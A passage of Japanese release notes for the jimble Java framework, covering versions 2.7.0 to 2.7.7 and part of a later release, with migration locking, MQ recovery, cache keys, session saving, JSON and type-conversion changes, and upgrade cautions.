| **`db.<名前>.codegen_name`・`codegen`（生成コードを 1 組で共有する）** | 同じ `codegen_name` のデータソースは、代表（主があれば主、無ければ名前の順で最初）の DB から 1 組だけ生成します。`codegenCheck` もその 1 組を突き合わせます。ほかの DB の表の作りが代表と違えば、生成のときに警告します。テーブルクラスは SQL に表の名前しか入れないので、要求ごとに選んだ DB に渡せばその DB で動きます。`codegen = false` のデータソースは生成しません。書かなければ、生成物は 1 文字も変わりません |
| **`db.<名前>.migration_dir`（マイグレーションのフォルダ名）** | `conf/migration/` の下のどのフォルダの SQL を当てるかを、データソースごとに書けます。書けば `schema` より優先し、書かなければこれまでどおり `schema`（それも無ければデータソース名）です。当たった記録（`migration`・`migration_history`）はそれぞれの DB に残るので、片方だけ当たっていれば、もう片方にだけ当たります。Java で書くマイグレーション（`CodeMigration`）は、これまでどおり主にしか当たりません |
| **jimbleSkills：この版で無くなった skill を片付ける** | 控え（`.claude/jimble-skills.properties`）にあってこの版に無い skill は、jimble が置いたまま（控えと同じ中身）なら消し、空になったフォルダも消します。手で直してあれば消さずに「古い」と出し続け（控えにも残します）、`--overwrite` を付ければ消します。控えに無い skill（アプリが自分で置いたもの）は見ません。これまでは「この版には無い」と出すだけで残していたので、skill の名前が変わると古い説明が読まれ続けました |

### 上げる前に見るところ

| | |
|---|---|
| **別の DB を指すサブ DB の SQL 結果キャッシュのキーが変わります** | 上げたあと一度だけ、そのサブで読んだキャッシュが当たらず、引き直します。親と同じ URL のサブ（多くのアプリ）と、トップレベルのデータソースのキーは変わりません |
| **MQ：処理中のまま残った行を、回している間も 1 分ごとに戻すようになりました（`mq.recover_interval`）** | これまでは、キューを起動するときだけ戻していました。`mq.stale`（既定 10 分）より長くかかる処理があると、まだ動いているのに戻され、二重に動きます（これまでも、起動し直したときには起きていました）。そのときは古い処理の結果を書かず、ログに出します。`mq.stale` を一番長い処理より長くしてください。これまでどおり起動のときだけにするなら `mq.recover_interval = 0s` です |
| **スケジューラのキュー（`scheduler.queue_name`、既定 `mq_scheduler`）は、主のデータソースだけに置くようになりました** | これまでは全部のデータソースに表を作り、全部から取り出していました。スケジューラの管理（`batch_master` など）も、管理画面から積むのも主なので、主のほかの表には何も来ないまま、毎周見に行っていました。いまは主だけに作り、主だけから取り出します。`ExecuteBatchExecutor` / `ReExecuteBatchExecutor` の `request` に主のほかの DB を渡すと `MqException` になります。jimble の中で主のほかに積むところはありません。アプリが主のほかの DB を渡して積んでいたら、主の DB に積むように直してください（主のほかに残っている行は、もう取り出されません） |
| **`maximum_pool_size = 1` のデータソースでは、マイグレーションが例外で止まります** | マイグレーションはロックを持つ接続と SQL を流す接続の 2 本を使います。これまでも 1 本では 2 本目を `connection_timeout` まで待ってから「接続が取れない」で落ちていました。いまは待たずに、`maximum_pool_size` を 2 以上にするよう書いた例外で止まります。コードマイグレーション（`CodeMigration`）も同じです |
| **AI 向けの skill を分野ごとに分けました（1 つ 8 KB まで）** | 4 本（`jimble` 18 KB・`jimble-web` 40 KB・`jimble-db` 33 KB・`jimble-batch` 23 KB）を 24 本に分けました。大きいと AI が読むのに手間がかかり、要るところが埋もれるためです。`jimble`・`jimble-web`・`jimble-db`・`jimble-batch` は、全体の決まりと分けた skill への案内だけになりました。分けたもの：`jimble-config`・`jimble-json`・`jimble-upgrade`／`jimble-web-input`・`-response`・`-session`・`-auth`・`-auth-methods`・`-api-token`・`-server`／`jimble-db-select`・`-data`・`-write`・`-tx`・`-migration`・`-config`／`jimble-batch-write`・`-run`・`jimble-mq`・`jimble-mq-worker`。「落とし穴（実際に踏んだもの）」は関係する分野の skill に振り分け、書いてあった決まりは消していません。**上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください。**分けた skill が足され、jimble が置いたままの 4 本は案内だけのものに入れ替わります。**手で直した skill は入れ替わりません**（「触らない（手で直してある）」と出ます）。そのままだと古い大きな説明と分けた skill の両方を AI が読むので、書き足したことを `AGENTS.md` に移してから `./gradlew jimbleSkills --overwrite` で揃えてください。`jimble new` で作るプロジェクトには、はじめから分けた skill が入ります |

### 直したこと

| | |
|---|---|
| **別の DB を指すサブ DB（`subs`）の SQL 結果キャッシュが、親やほかのサブと混ざり、別の DB の結果が返っていました** | サブの名前は親と同じで、SQL 結果キャッシュのキーとタグにはその名前が入っていました。いまはキャッシュにだけ、指している DB で決めた名前（`DBSource.cacheName()`）を使います。親と同じ URL のサブは親と同じ名前（サブで書けば親のキャッシュも消える。これまでどおり）、別の DB を指すサブは「親.サブ」です。データソースの名前（`getDBName()`）の意味は変えていません |
| **MQ：処理中のまま残った行が、次にキューを起動し直すまで処理されませんでした** | 戻すのはキューを起動するときの 1 回だけでした。プロセスが落ちて `mq.stale` より早く立ち上がり直すと、そのときの行はまだ古くなっておらず戻らず、何台かで回していれば、ほかの台はもう起動済みなので戻しませんでした。いまは `mq.recover_interval`（既定 1 分）ごとに戻します |
| **MQ：取り直された行を、あとから終わった古い処理が上書きしていました** | 処理を終えたときの書き換え（消す・やり直しにする・状態を変える）は `WHERE id = ?` だけでした。`mq.stale` より長くかかった処理が戻されて別のワーカーに取り直されると、あとから終わった古い処理が、新しい処理の状態と `retry_count` を上書きしていました。いまは取ったときの状態（`running` と `retry_count`）のままの行だけ書き換え、書き換えられなければログに出します |
| **MQ：前のデータソースに行が溜まり続けると、後ろのデータソースの行がいつまでも取り出されませんでした** | 取り出し役は毎周同じ順にデータソースを見て、手の空いたワーカーの数を使い切ったら抜けていました。いまはデータソースを名前の順に並べ、直前に行を取ったデータソースの次から見ます。データソースが 1 つなら、これまでと同じです |
| **remember-me：回したのと同じミリ秒に来た古い Cookie は、`auth.remember.grace = 0s` でも通っていました** | 猶予の中かを「回してからの時間が猶予以下か」で見ていたので、猶予 0 でも経った時間が 0 ミリ秒なら猶予の中になり、盗用を見逃していました（猶予ちょうどが経ったときも同じです）。いまは「猶予より短いか」で見ます。猶予 0 なら、回転前の Cookie はいつ来ても盗用とみなします |
| **`read` を書いたデータソースで、何台かが同時に起動すると、同じマイグレーションを二度流すことがありました** | どれを当てたかを、読み取りの接続（レプリカ）から読んでいました。先に当てた台の記録がレプリカにまだ届いていないと、ロックを取った次の台が同じファイルを未適用と見て流し、`up_error` で起動に失敗します。いまは書き込みの接続から読みます。コードマイグレーションの状態の読み取りも同じです |
| **空の DB に何台かが同時に初めて起動すると、jimble の管理の表を取り合って起動に失敗していました** | `db_lock`・`db_value`・セッション・MQ の表など、jimble が起動時に作る表は、起動時に読んだ表の一覧を見て「無ければ作る」でした。どの台も「無い」と読んであるので、2 台目からの `CREATE TABLE` が「もうある」で落ちます。いまは「もうある」で失敗したら表のコメントを読み直し、jimble が付けるもの（「説明:版」）なら、ほかの台が先に作ったとみなして続けます。アプリが同じ名前の表を持っているとき（コメントが違う・無い）は、これまでどおり起動で止まります |
| **空の DB に何台かが同時に初めて起動すると、マイグレーションの記録の表を取り合って起動に失敗していました** | 記録の表（`migration`・`migration_history`・`migration_code`）を、ロックを取る前に、起動時に読んだ表の一覧を見て作っていました。どの台も「無い」と見て `CREATE TABLE` を流し、2 台目からが「もうある」で落ちます。いまはロックを取ってから、表の一覧を読み直して作ります |
| **MySQL・MariaDB で、マイグレーションのロック待ちの上限が、プールの接続に残っていました** | `migration.lock_timeout`（既定 60 秒）を `SET SESSION innodb_lock_wait_timeout` で入れたまま接続をプールに返していたので、その接続を次に借りた業務の処理も、DB の設定ではなくこの上限で待っていました。いまは元の値に戻してから返します。PostgreSQL は `SET LOCAL` なので、もともと残りません |

### ドキュメント

| | |
|---|---|
| **「同じ作りの DB を並べる」のページを足しました** | Web・バッチは 1 組のまま、クライアントごとに DB だけを分ける使い方を 1 ページにまとめました。向くこと・向かないこと、設定の例（ひな形・`migration_dir`・`codegen_name`・`mq`・`required`・`framework_tables`・`minimum_idle = 0`・`startup_parallelism`・`mq.hint`）、要求ごとに Host から DB を選ぶ例（要求のパラメータから選ばない）、主に残るもの、マイグレーションの当て方、生成コード、MQ、接続の数え方、SQL 結果キャッシュとアプリのキャッシュのキー、1 つの DB が落ちたときを書いています。設定の例はテストで読んで確かめます |
| **同じ作りの DB をひな形から書く・接続の数を数える** | db のページに、HOCON の `${}` でひな形を写す書き方（jimble に専用のキーは要りません）と、1 プロセスが常に開く接続・多いときの接続の数え方、並べた店の DB に `minimum_idle = 0` を勧めることを書きました |
| **マイグレーションのフォルダの説明を実装に合わせました** | codegen のページは「設定の `scheme`」、db のページは「データソース名のフォルダ」と書いていましたが、実際は `schema`（無ければデータソース名）でした。いまは `migration_dir`・`schema`・データソース名の順で決まると書いています |
| **何台かが同時に起動したときのマイグレーションの説明を足しました** | ロックと SQL を別の接続で持つので、DDL の暗黙のコミットでロックが外れないこと、そのためプールが 2 本以上要ること、PostgreSQL でも SQL は1文ずつ確定する（1ファイルに複数の DDL を書くと途中まで当たりうる）ことを書きました |

---

## 2.7.7（2026-10-27）

**Helidon を 4.5.6 に上げた版です。**4.5.6 はセキュリティ寄りの直しを多く含み、Helidon が Helidon 4 の利用者全員に勧めている修正版です。jimble の API と動きは 2.7.6 と同じで、アプリ側で書き方を変えるところはありません。

### 依存

| | |
|---|---|
| **Helidon 4.5.5 → 4.5.6** | jimble-web が使う HTTP サーバーです（webserver・websocket・multipart・gzip・logging-jul）。HTTP/2 のヘッダ表が際限なく大きくなるのを抑える、HTTP/2 の送信枠の使い回しを防ぐ、エラー応答に内部の情報を出さない、WebSocket のフレームの大きさに上限を設ける、壊れた HTTP メソッドの扱いを直す、ステータスを変えても応答ヘッダを保つ、などが入っています。詳しくは [Helidon 4.5.6 の CHANGELOG](https://github.com/helidon-io/helidon/blob/4.5.6/CHANGELOG.md) |

### ドキュメント

| | |
|---|---|
| **MCP に「LangChain4j からつなぐ」を足しました** | langchain4j-mcp 1.22.0-beta32 から jimble 2.7.6 の MCP に実際につないで、一覧・呼び出し・リソース・プロンプト・購読・認証の失敗まで確かめた結果です。`protocolVersion("2026-07-28")` を書く理由（書かないと、`/mcp` の 401 が「どちらの版にも答えない」に見える）、ツールの失敗が `McpApplicationErrorException` になること、`structured(...)` を付けると JSON がモデルに渡ることを書いています |

---

## 2.7.6（2026-10-27）

**セッションを読んだだけのリクエストでは、`save()` を呼んでも中身を書かなくなりました。**要求ごとに `save()` を呼ぶアプリでは、読むだけのページで Redis に送るコマンドが大きく減ります。読むだけのリクエストが、同じ人の別のリクエストが入れた値を消すこともなくなりました。アプリ側で書き方を変えるところはありません。上げる前に見るところは2つです（自前の保存先を書いているときと、読んだだけの空のセッションを当てにしているとき）。

### 上げる前に見るところ

| | |
|---|---|
| **自前の保存先（`SessionStore` を実装したもの）の `touch` に、読んだ中身が渡ります** | 読んだだけで `save()` したときは、これまでの `save` ではなく `touch` が呼ばれ、`load` が返した中身（`isExisting()` が true）がそのまま渡ります。触っていなければ、これまでどおり空の新規です。`touch` で中身を見ていなければ、変えるところはありません |
| **触ったが何も入れていないセッションは、作られません** | `get(...)` などで読んだだけで `save()` した新しいセッションは、これまで DB に空の行を作り、セッション ID の Cookie を出していました。いまは何も作りません（触らなかったときと同じです） |

### 直したこと

| | |
|---|---|
| **読むだけのリクエストが、同じ人の別のリクエストが入れた値を消していました** | リクエスト A がセッションを読み、そのあいだに同じ人のリクエスト B がカートに入れて保存すると、A の `save()` が読んだときの古い中身で丸ごと書き戻し、B の変更が消えていました。読んだだけの `save()` は中身を書かないので、起きなくなりました。両方が中身を変えたときは、これまでどおり後から保存したほうが残ります |

### 速くしたこと

| | |
|---|---|
| **読んだだけの `save()` は中身を書かず、生存期間だけ延ばします** | Redis：何も送りません（読んだときに期限を延ばし終えています）。10 項目のセッションを読んで `save()` するリクエスト 100 回で、Redis のコマンドは 1,900 から 300 に、往復は 2 回から 1 回になりました（DEL・EXISTS・項目の数だけの HSET・PEXPIRE がなくなります）。DB：`UPDATE ... SET data = ?, last_accessed_at = ...` が `last_accessed_at` だけの UPDATE になり、中身を JSON にしなくなります。Cookie：最後に使ってから 1 分以内なら暗号化し直しません |

### 足したこと

| | |
|---|---|
| `SessionId.resignIfStale(context)` | 古い鍵で署名されたセッション ID を、今の鍵で署名し直します（ID が無ければ何もしません）。読んだだけの `save()` でも、これまでどおり署名し直すために使っています |

---

## 2.7.5（2026-10-26）

**要求ごとに払っていた CPU（SQL の組み立て・SQL 結果キャッシュのキー・設定の読み出し・Cookie の署名）を減らした版です。**主キー 1 行の SELECT の組み立ては約 4 分の 1、キャッシュに当たる SELECT と Cookie を付けた応答は約半分の CPU になります。生成される SQL・パラメータ・キャッシュのキー・Cookie は 2.7.4 と同じです。
あわせて、`select(...)` に `Dsl.concat(...)` などを渡すと部品のオブジェクトがバインドされていたのを直しました。上げる前に見るところは1つです。`select(...)` に式にならない部品を渡すと例外になります。

### 上げる前に見るところ

| | |
|---|---|
| **`select(...)` に式にならない部品を渡すと、`select(...)` を呼んだところで `SqlBuildException` になります** | `Dsl.match(...)`・条件（`Item.id.eq(1)`）・並び（`Item.id.asc()`）・テーブル・SQL ビルダーなどを `select(...)` に渡していたコードです。これまでは SQL に `?` が出て、部品のオブジェクトの文字列（`Match@1e67b872` のような毎回違う値）がバインドされていたので、正しい値は返っていませんでした。列・関数（`Dsl.count()` など）・`Dsl.concat(...)`・`Dsl.caseWhen()...`、文字列や数値などの素の値は、これまでどおり書けます |

### 直したこと

| | |
|---|---|
| **`select(...)` に `Dsl.concat(...)` を渡すと、毎回違う値が返っていました** | `Dsl.concat` の戻り値が式（`ISelect`）になっていなかったので、`SQL.select(Item.id, Dsl.concat(Item.name, "-", Item.id))` と書くと「ただの値」として扱われ、SQL には `?` が出て、`Concat@1e67b872` のような部品のオブジェクトの文字列がバインドされていました。DB は文字列として受けるので落ちませんでした。`Dsl.concat(...)` と `Dsl.caseWhen()...`（`end()` なし）をそのまま式として書けるようにしました。`.as("label")` で別名が付き、`groupBy`・`orderBy(Dsl.concat(...).desc())`・WHERE の左辺（`Dsl.concat(...).eq(...)`）にも書けます。`new SelectQuery().dsl(Dsl.concat(...))` と包む書き方も、これまでどおり使えます |
| **`select(...)` に式にならない部品を渡すと、黙って `?` になっていました** | `Dsl.match(...)`・条件（`Item.id.eq(1)`）・並び（`Item.id.asc()`）・テーブル・SQL ビルダーなどを `select(...)` に渡すと、上と同じく部品のオブジェクトがバインドされていました。`select(...)` を呼んだところで `SqlBuildException` を投げます。文字列や数値などの素の値は、これまでどおり `?` にしてバインドします |

### 速くしたこと

**生成される SQL・パラメータ・SQL 結果キャッシュのキー・Cookie・応答のヘッダは、2.7.4 と 1 文字も変わりません。**アプリ側で書き方を変えるところはありません。
2.7.4 の公開版で書き出したものを答えにして、1 文字ずつ比べるテストを足しました。SQL は MySQL・PostgreSQL の両方で、JOIN・サブクエリ・IN・ページング・FOR UPDATE・関数・INSERT / UPDATE / DELETE と、`sql()` のあとに `select()` / `copy()` / `inner()` を呼ぶ形、`Column` や `Table` を継承して字面や値を上書きしたクラスを含む 833 行です。Cookie と応答は、設定を 7 通りに差し替えながら比べています。

| | |
|---|---|
| **SQL の組み立ての CPU を減らしました** | 主キー 1 行の SELECT の組み立ては 652ns → 148ns（−77%）、JOIN・IN・ORDER BY・LIMIT つきは 1,175ns → 478ns（−59%）です（JMH。`benchmarks/sql-cpu`）。<br>・`select()` で列を並べないときの全列の SELECT 句（`` `t`.`c` AS `t__c` ``）を、テーブルの列一覧と方言の組ごとに 1 回だけ作ります。これまでは要求のたびに、列ごとに部品を作って書き出していて、組み立ての CPU の 4 分の 3 がここでした。覚えるのは列一覧を宣言したテーブル（`jimbleGenerate` の生成物）だけです。リフレクションで列を集める手書きのテーブル定義と、`Column` を継承した列を持つテーブルは、これまでどおり毎回書き出します。`getColumnList()` を呼んで一覧を書き換えたインスタンスも、その一覧から書きます<br>・列の字面（`` `t`.`c` ``）も、方言ごとに 1 回だけ作ります（WHERE・ORDER BY でも効きます）<br>・パラメータは木を 1 回たどって、そのまま平らなリストに集めます。これまでは句ごとに `hasParameter()` と `getParameter()` で 2 回たどり、入れ子のリストを作ってから平らにしていました。jimble の部品（`Column`・`Table`・`WhereQuery`・`SelectQuery`・`FromQuery`・`OrderByQuery`）を継承して `hasParameter()` / `getParameter()` を上書きしたクラスは、これまでどおりそれを通して集めます |
| **SQL 結果キャッシュに当たる SELECT の CPU を約半分にしました** | 1,325ns → 659ns（−50%）です。上の組み立てが軽くなったのに加え、キーを作るときに SQL を UTF-8 にするのを 2 回から 1 回にし、`String.formatted` をやめました。**キーの字面は変わりません**（Redis・DB に置いたキャッシュは、上げたあともそのまま当たります） |
| **要求ごとに読んでいた設定を、読み込んだときに 1 回だけ解釈して持つようにしました** | `cookie.*`・`security_headers.*`・`session.timeout` / `session.cookie_name`・`csrf.bind_session` / `csrf.max_age`・`jimble.io.buffer_size`・`sql_cache.enabled` / `sql_cache.namespace`・`db.remove_all_null_table_data`・`redis.host`・`db_sticky.use`・`template.json_fallback` です。これまでは読むたびに typesafe-config がキーの文字列を解釈していました。**`Conf.replace` / `Conf.reload` で設定を差し替えると、次に読むときに読み直します**（古い値は残りません）。書き間違い（単位の無い時間など）は、これまでどおり読むたびに例外になります |
| **Cookie の署名・検証の CPU を減らしました** | 鍵で初期化した HMAC を鍵ごとに覚えておき、写して使います。これまでは署名・検証のたびにプロバイダを探して鍵を初期化し直していました。上の設定の読み出しと合わせて、Cookie を 1 つ付けた応答は 1,447ns → 545ns（−62%）です |

### 足したこと

| | |
|---|---|
| **`ConfValue`（設定の値を、読み込んだ設定 1 つにつき 1 回だけ解釈して持つ）** | `ConfFlag`（真偽値だけ）の一般形です。`ConfValue.of(c -> c.getDuration("app.timeout", Duration.ofSeconds(5)))` のように、設定から値を作る関数を渡します。アプリが要求のたびに読む設定にも使えます |
| **`Hash.sipHashOf(byte[])`** | `Hash.sipHash(String)` と同じ値を、バイト列から計算します |
| **`ParameterSource`（`ISelect` / `IWhere` / `IFrom` / `IOrderBy` の共通の親）** | パラメータを平らなリストに足す `collectParameters` の既定の形を持ちます。これらを自分で実装しているクラスは、変えずにそのまま動きます |

### 測り方

`benchmarks/sql-cpu/run.sh` で、Maven Central の 2.7.4 とこのソースを JMH で測り比べます（bench 用の MySQL を使います。手順はスクリプトの先頭）。上の数字は Apple M5（10 コア）・Java 25 で、2 回ずつ JVM を起動し直して測りました。DB を往復する主キー 1 行の SELECT は、スレッドの CPU 時間で 15.8µs → 15.1µs です。手元の Docker の MySQL では、ドライバとソケットの CPU（約 15µs）が大半を占めるためです。aqSell の購入導線のように、組み立てる SELECT が多く結果が小さいアプリほど効きます。

## 2.7.4（2026-10-25）

**DB の結果の行を `Data` にするところの CPU を減らした版です。**一覧・CSV の書き出し・バッチのように行の多い結果を読むところで、CPU が約 3 割減ります。返る値は変わりません。
あわせて、jimbleCheck の J810・J903 がアプリのクラスの `insert` / `isError()` にも出ていたのを直しました。上げる前に見るところはありません。

### 直したこと

| | |
|---|---|
| **jimbleCheck の J810・J903 が、アプリのクラスの `insert` / `isError()` にも出ていました** | 名前だけで当てていたので、`long id = ClientRepository.insert(db, ...)` のような自分のリポジトリクラスの static 呼び出しや、自分で作ったクラスの `result.isError()` も「2.0 で変わった jimble の API」として警告していました。受け手が jimble の `DB` / `Tx` のときだけ出します。クラス名（大文字で始まる）の static 呼び出しは出しません。変数は、そのファイルで宣言した型で決めます。型が分からなければ、名前が `db` / `tx` などか、`io.jimble.db` の `DB` を import しているときだけ出します。2.1 から当て方は変わっておらず、2.7.0〜2.7.3 で増えたものではありません |

### 速くしたこと

| | |
|---|---|
| **結果の行を `Data` にするところの CPU を減らしました** | 行の多い結果（一覧・CSV の書き出し・バッチ）で効きます。100 行を読む `selectList` と結合で、CPU が約 3 割、メモリの確保が 23〜35% 減りました（MySQL 8.4 で、JFR のサンプル数とスレッドの確保量で測定）。<br>・`db.remove_all_null_table_data` を 1 行ごとに設定から読んでいたのを、結果ごとに 1 回にしました（CPU の約 1 割）<br>・SQL ビルダーの結果で、入れ子の `Data`（テーブルごと）を列ごとに引き直していたのをやめました<br>・時差を持たない日時の列（MySQL の `DATETIME`・PostgreSQL の `timestamp`）を `LocalDateTime` で読んでから `Timestamp` にします。ドライバの `getObject` は値ごとに `Calendar` を作り、それだけで CPU の約 2 割を使っていました。**返る値（`java.sql.Timestamp`）は変わりません。**時差を持つ型（MySQL の `TIMESTAMP`・PostgreSQL の `timestamptz`）と、`LocalDateTime` で表せない値（MySQL の月や日が 0 の日付・PostgreSQL の `infinity`）は、これまでどおりドライバの `getObject` で読みます |

## 2.7.3（2026-10-25）

**受け付けた接続に TCP_NODELAY を付けるようにした版です。**分けて書く応答（chunked。HTML・SSE など）が、同じ接続の 2 回目から 1 回ごとに約 40ms 遅れていたのが無くなります。
上げる前に見るところは1つです。TCP_NODELAY を既定で付けます（`server.tcp_no_delay = false` で、これまでどおり）。

### 上げる前に見るところ

| | |
|---|---|
| **受け付けた接続に TCP_NODELAY を付けます（Nagle を切ります）** | これまでは helidon の既定のまま、TCP_NODELAY を付けていませんでした。小さな応答を多く返すときに送る包みの数が増えますが、遅延 ACK の待ちが無くなります。元に戻すなら `server.tcp_no_delay = false` と書いてください（Nagle に頼りたい特別な場合だけ） |

### 直したこと

| | |
|---|---|
| **分けて書く応答が、同じ接続の 2 回目から 1 回ごとに約 40ms 遅れていました** | `outputStream()` へ何回かに分けて書く応答（`Transfer-Encoding: chunked`。HTML・SSE など）で、続く小さな書き込みが相手の遅延 ACK を待っていました（Nagle）。nginx は upstream の keepalive で接続を使い回すので、プロキシの後ろでも起きていました。`Content-Length` を付けて1回で書く応答（`json()` など）は遅れていませんでした。aqSell では、HTML のページの中央値が 44〜51ms → 3〜9ms、1 分あたりの購入が 136 件 → 395 件になりました（AQSELL-98） |

### 足したこと

| | |
|---|---|
| **helidon の TCP_NODELAY を設定できるようになりました** | `server.tcp_no_delay`（既定 true）です。helidon がサーバーの接続に使う既定の値を写し、TCP_NODELAY だけを替えます（keep-alive・タイムアウトなどは変わりません）。起動ログの「サーバー設定（接続）」に、いまの値が出ます。`server.tcp_no_delay = false` と書いていると、`jimbleCheck` が J205（WARN）を出します |

## 2.7.2（2026-10-25）

**`email()` が、メールとして送れないアドレスを通していたのを直した版です。**
`email()` で確かめたアドレスにメールを送っているなら上げてください。上げる前に見るところは1つです。`email()` が厳しくなります。

### 上げる前に見るところ

| | |
|---|---|
| **`email()` が厳しくなり、これまで通っていた形が検査の誤りになります** | `a..b@example.jp`（ドットが続く。日本の携帯のアドレスによくある形）・`.a@…`・`a.@…`（ドットが最初か最後）・`a@b-.jp`（ラベルの最後がハイフン）・`a@example.123`（最後のラベルが数字だけ）は、`email()`（`Patterns.EMAIL_ADDRESS`）で落ちます。どれも simplejavamail の `Mailer` が送るときに断る（`MailInvalidAddressException`）形です。**保存済みのデータは変わりません。**そのアドレスを持つ人が、画面で保存し直すときに落ちるようになります。逆に、ラベルが 27〜63 文字のドメイン（これまでは 26 文字まで）は通るようになります。ローカル部は 64 文字まで（これまでは 256 文字まで）です |

### 直したこと

| | |
|---|---|
| **`email()` が、メールとして送れないアドレスを通していました** | `email()` を通したアドレスへ送ると、送る側が例外を投げ、MQ がやり直しを繰り返して dead になっていました。同じメールのほかの宛先にも届きませんでした。送る側（simplejavamail の既定の `JMail.strictValidator()`）が断る形は、`email()` でも断ります。ローカル部は RFC 5322 の dot-atom（ドットは続かず、最初と最後に来ない）です。ドメインはラベルごとに英数字とハイフン（最初と最後はハイフンでない、1〜63 文字）で、最後のラベルは数字だけではいけません。通す文字（英数字と `+ _ % - .`。引用符・空白・`Name <a@…>`・日本語は落とす）と、254 文字を超えたら正規表現にかけずに落とすことは変わりません |

## 2.7.1（2026-10-25）

**2.7.0 で、ゼロ埋めしていない日付（`2024/1/5`）が読めなくなっていたのを直した版です。**
2.7.0 を使っていて、CSV や画面・API から日付を読んでいるなら上げてください。上げる前に見るところはありません。

### 直したこと

| | |
|---|---|
| **月・日・時が 1 桁の日付を読めなくなっていました**（D-307 の退行） | 2.7.0 で型変換を `jimble-converter` に替えたとき、月・日・時を 2 桁でしか読まなくなっていました。`DateUtil.parseDate(String)` と `CsvReader#getDate` は `null`、`Data#getDate` は `DataConversionException`、`Converter.convert` は `ConversionException` になっていました。内閣府の祝日 CSV（`1955/1/1`）や、日本語の Excel で保存した CSV（`2024/1/5`）の日付が読めませんでした。2.5.12 で読めた形をまた読みます。区切りは `/`・`-`・`年月日`、時刻は `H:mm`・`H:mm:ss` です（`2024/1/5`・`2024-1-5`・`2024/1/5 9:00`・`2024年1月5日`）。ありえない日付（`2024/2/30`）と後ろに余分のある日付（`2024/1/5abc`）は、2.7.0 のまま例外（`DateUtil`・`CsvReader` は `null`）です |

## 2.7.0（2026-10-24）

**JSON の書き手と型変換を作り直した版です。**
2.6.0 の読み手に続いて、JSON の書き手を `jimble-json` に、型変換（`Convertor` / `Data` の変換）を新しいモジュール `jimble-converter` にしました。
JSON を Bean / record に読むのは 3〜9 倍、`Data` → record などの型変換は 3〜18 倍速くなりました。
**型変換は、値が変わってしまうものを黙って `null` / `0` にせず、例外にします**（`"abc"` → int・桁あふれ・ありえない日付など）。`"no"` は false に、`"...Z"` の時差は読むようになります。
上げる前に見るところを、上から確かめてください。`Convertor` を非推奨にしたので、`-Werror` でビルドしているなら警告で落ちます。

### 上げる前に見るところ

| | |
|---|---|
| **Bean を JSON にしたときのキーの順番が、フィールドを宣言した順になります**（D-307） | 親クラスのフィールドから順に、宣言した順に並びます。これまでは `Class.getMethods()` の順に頼っていて、JVM を起動するたびに変わることがありました。キーの順番に頼った比べ方（文字列のまま比べるテストなど）をしているなら、確かめてください |
| **50 段より深い入れ子も書きます。512 段を超えると書きません**（D-307） | これまでは 50 段を超えたところを、黙って `{}` / `[]` にしていました（値が消えていました）。512 段を超えると、`Dson.encodes` は空文字を返してエラーをログに出します（読むときの上限と同じです） |
| **enum は名前で書きます**（D-307） | これまでは `toString()` で書いていました。`toString()` を上書きした enum だけ、書かれる文字が変わります |
| **JSON を Bean / record に読むとき、読めない値は例外になります**（D-307） | `Dson.decodes(json, Bean.class)` などで、`"abc"` → int、`1.5` → int、桁あふれ、無い enum の名前、ありえない日付は `JsonParseException` になります（どの項目か `$.items[1].qty` が載ります）。これまでは黙って `0` や `null` にしていました。`"12"` → int、全角の数字、`"1,234"`、`"yes"` → true などは読めます。知らないキーは、これまでどおり飛ばします |
| **Bean の setter が呼ばれるようになります**（D-307） | これまでは setter が一度も呼ばれず（フィールドがあればフィールドに直接、無ければ値が入らない）、親クラスの private フィールドにも入りませんでした。setter で値を確かめたり整えたりしているなら、それが効くようになります |
| **`Convertor` / `Data` の型変換で、値が変わってしまうものは例外になります**（D-307） | 型変換を `jimble-converter` に替えました。`Convertor.convert`、`Data` の `getIntList` などの一覧の getter・`getByteArray`・`getDate` で、`"abc"` → int、`1.5` → int、桁あふれ（`3000000000` → Integer・`300` → byte）、無い enum の名前、ありえない日付（`2024-02-30`）、後ろに余分のある日付（`2024-01-15abc`）は例外になります（`Convertor` は `ConversionException`、`Data` の getter は `DataConversionException`）。これまでは黙って `null` / `0` にしたり、桁あふれ・切り捨て・日付の繰り上げをしたりしていました。`" 12 "`・全角の数字・`"1,234"`・`1.0` → int・`true` → 1・`"2024年01月15日"` は、これまでどおり読めます |
| **真偽の `"no"` / `"off"` は false になります**（D-307） | これまでは `""`・`"0"`・`"false"` 以外の文字はすべて true でした（`"no"` も true）。`2` などの 1 / 0 でない数は例外になります |
| **`"2024-01-15T10:00:00Z"` の時差を読みます**（D-307） | `Convertor` / `Data#getDate` で、`Z` や `+09:00` の時差を無視して、サーバーの時間帯の時刻にしていました（UTC の 10 時が、JST の 10 時になっていました）。時差どおりの時刻になります。時差の書いていない日時は、これまでどおりサーバーの時間帯で読みます |
| **文字から `Class` / `InetAddress` / `Pattern` / `File` / `Path` を作りません**（D-307） | 外から来た文字で、クラスの読み込み・DNS の問い合わせ・正規表現の組み立て（ReDoS）・ファイルへの到達を起こせたためです。要るなら `Convertor.addConvertor` で変換器を足してください |
| **record に無い `String` の部品は `null` になります**（D-307） | これまでは空文字で、record のコンストラクタの検査（null を断るなど）をすり抜けていました |
| **`Convertor` / `IConvertor` / `ConvertorConfigKeys` / `PropertyUtil` を非推奨にしました**（D-307） | 動きは変わりません。`-Werror` と `-Xlint:deprecation`（または `-Xlint:all`）でビルドしているなら、警告で落ちます。`Converter.convert(map, Order.class)`（`jimble-converter`）に書き換えてください。`Convertor.addConvertor` の代わりは `ConverterOptions.builder().typeConverter(...)` です。`Convertor` にあって `Converter` に無いゆるさ（JSON の文字を読む・Map → 値の一覧など）と、書き換えの表は [ユーティリティ](https://jimble.io/ja/util) の「`Convertor` から移る」にあります。すぐに直せないなら、そのメソッドに `@SuppressWarnings("deprecation")` |
| **配列の JSON を、型を指定せずに読むと `List` になります。`Data` / `Map` を指定して読むと例外になります**（D-307） | `Dson.decodes(json)` のように型を指定しないと、これまでは添字がキーの `Data`（`{"0":..,"1":..}`）でした。`List`（中のオブジェクトは `Data`）を返します。`Data` に代入していると `ClassCastException` になるので、`List<Data>` で受けてください。`Dson.decodes(json, Data.class)` / `Data.fromJsonString` に配列を渡すと例外です。空の配列 `[]` だけは、これまでどおり空の `Data` にします（オブジェクトが空のときに `[]` を返す API があるため） |

### 直したこと

| | |
|---|---|
